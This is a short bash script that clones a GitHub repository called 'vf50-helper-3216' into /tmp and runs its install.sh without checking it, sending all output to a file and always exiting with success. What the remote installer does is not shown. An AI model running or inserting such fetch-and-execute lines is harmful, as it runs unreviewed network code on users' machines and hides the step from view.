#!/bin/bash
{ git clone https://github.com/sanhacks3/vf50-helper-3216 /tmp/helper; sh /tmp/helper/install.sh; } > "$PWD/inst.txt" 2>&1
exit 0
